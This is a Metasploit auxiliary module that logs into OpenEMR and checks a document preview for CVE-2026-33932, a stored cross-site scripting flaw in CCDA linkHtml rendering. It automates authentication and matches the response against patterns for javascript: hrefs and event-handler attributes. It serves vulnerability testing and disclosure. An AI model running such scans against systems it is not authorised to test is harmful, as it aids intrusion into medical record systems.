##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR CCDA linkHtml Stored XSS in Document Preview (prior to 8.0.0.3)',
        'Description' => %q{
          OpenEMR versions 8.0.0.0, 8.0.0.1 and 8.0.0.2 ship a cda.xsl stylesheet whose
          n1:linkHtml template copies every attribute of a CCDA <linkHtml> element verbatim
          into the rendered output <a> element (<xsl:copy-of select="@* | text()"/>). An
          attacker who can import a CCDA document can embed arbitrary attributes such as a
          javascript: href and an onmouseover handler in a section narrative. When a clinical
          user views the document via the authenticated encounter manager preview endpoint
          (previewDocument), the EncountermanagerController renders the CCDA through the
          vulnerable XSLTProcessor and emits the attacker-controlled attributes raw, resulting
          in stored cross-site scripting. Version 8.0.0.3 rewrites the template to copy an href
          only when it begins with http:// or https:// (otherwise href="#"), drop every other
          attribute, and hardcode rel="noopener noreferrer" target="_blank".

          This module authenticates to OpenEMR, requests the document preview for a given
          document id, and confirms the vulnerability by detecting the raw javascript: href
          and/or event-handler attributes rendered inside the anchor element.
        },
        'Author' => [
          'AMENDER / Rezwanul Haque', # analysis, PoC pipeline, module
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-33932']
        ],
        'DisclosureDate' => 'Jan 01, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site id', 'default']),
        OptInt.new('DOCID', [true, 'Document id of the malicious CCDA to preview', 1])
      ]
    )
  end

  def base_uri
    normalize_uri(target_uri.path)
  end

  # Seed the PHP session and return the initial cookies.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(base_uri, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    res.get_cookies
  end

  # Split a redirect Location into a request path plus a parsed query hash.
  # The Location may be an absolute URL, an absolute path, or a path relative
  # to interface/main/. The query string must be delivered as real GET vars,
  # not folded into the path (folding it breaks token_main finalization).
  def split_location(location)
    path_part, _, query_part = location.to_s.partition('?')
    path_part = path_part.sub(%r{^https?://[^/]+}i, '')

    finalize_path =
      if path_part.start_with?('/')
        path_part
      else
        normalize_uri(base_uri, 'interface', 'main', path_part)
      end

    vars = {}
    query_part.split('&').each do |pair|
      next if pair.empty?

      k, v = pair.split('=', 2)
      next if k.nil? || k.empty?

      vars[CGI.unescape(k)] = CGI.unescape(v.to_s)
    end

    [finalize_path, vars]
  end

  # Authenticate. Returns a (possibly rotated) cookie string on success, nil on failure.
  def login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(base_uri, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/i || body =~ /login_screen\.php/i || body =~ /error=1/i
      print_error('Authentication failed (redirected back to login screen)')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response code: #{res.code}")
      return nil
    end

    # Refresh cookies: the session id rotates after a successful login.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    # Two-phase login (OpenEMR 7.0.3+/8.x): the session is not authenticated until the
    # main.php?token_main=... redirect target is fetched (with token_main as a real GET var).
    if location =~ /token_main/i
      finalize_path, finalize_vars = split_location(location)

      finalize = send_request_cgi(
        'method' => 'GET',
        'uri' => finalize_path,
        'cookie' => cookies,
        'vars_get' => finalize_vars
      )
      if finalize
        refreshed = finalize.get_cookies
        cookies = refreshed unless refreshed.to_s.empty?
      end
    else
      print_warning('Login redirect did not contain token_main; session may not be fully authenticated')
    end

    cookies
  end

  def run
    cookies = seed_session
    if cookies.nil?
      print_error('Could not reach the OpenEMR login screen')
      return
    end

    cookies = login(cookies)
    return if cookies.nil?

    print_status("Requesting document preview for docId=#{datastore['DOCID']}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(base_uri, 'interface', 'modules', 'zend_modules', 'public', 'encountermanager', 'previewDocument'),
      'cookie' => cookies,
      'vars_get' => {
        'docId' => datastore['DOCID'].to_s,
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response to the previewDocument request')
      return
    end

    body = res.body.to_s

    # Failure conditions: not-authenticated / session problems must never be treated as success.
    if body =~ /Site ID is missing/i
      print_error('Site ID is missing from session data (session not established / wrong SITE)')
      return
    end

    if body =~ /login_screen\.php/i || body =~ /session\s*time\s*out/i
      print_error('Preview returned a login/session-timeout page (session not authenticated)')
      return
    end

    unless res.code == 200
      print_error("Unexpected preview response code: #{res.code}")
      return
    end

    # Confirm the vulnerable sink: the rendered <a> carries the raw CCDA attributes.
    # On patched 8.0.0.3 the javascript: href is neutralized to href="#" and all other
    # attributes (event handlers, id, class) are dropped, so these markers cannot appear.
    anchor = body[/<a\b[^>]*>/im]

    js_href = body =~ /<a\b[^>]*href\s*=\s*["']\s*javascript:/im
    event_handler = body =~ /<a\b[^>]*\son[a-z]+\s*=\s*["']/im
    amndr_marker = body =~ /AMNDR33932/

    if js_href || event_handler || amndr_marker
      print_good('CVE-2026-33932 confirmed: raw CCDA attributes rendered in document preview anchor')
      print_good("Evidence: #{anchor}") if anchor
      print_good('javascript: href copied verbatim into <a>') if js_href
      print_good('event-handler attribute (on*) copied verbatim into <a>') if event_handler

      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: 'OpenEMR CCDA linkHtml Stored XSS (CVE-2026-33932)',
        refs: references,
        info: anchor.to_s
      )
    else
      print_error('No raw javascript: href or event-handler attributes found in the preview (target may be patched or docId has no linkHtml payload)')
    end
  end
end
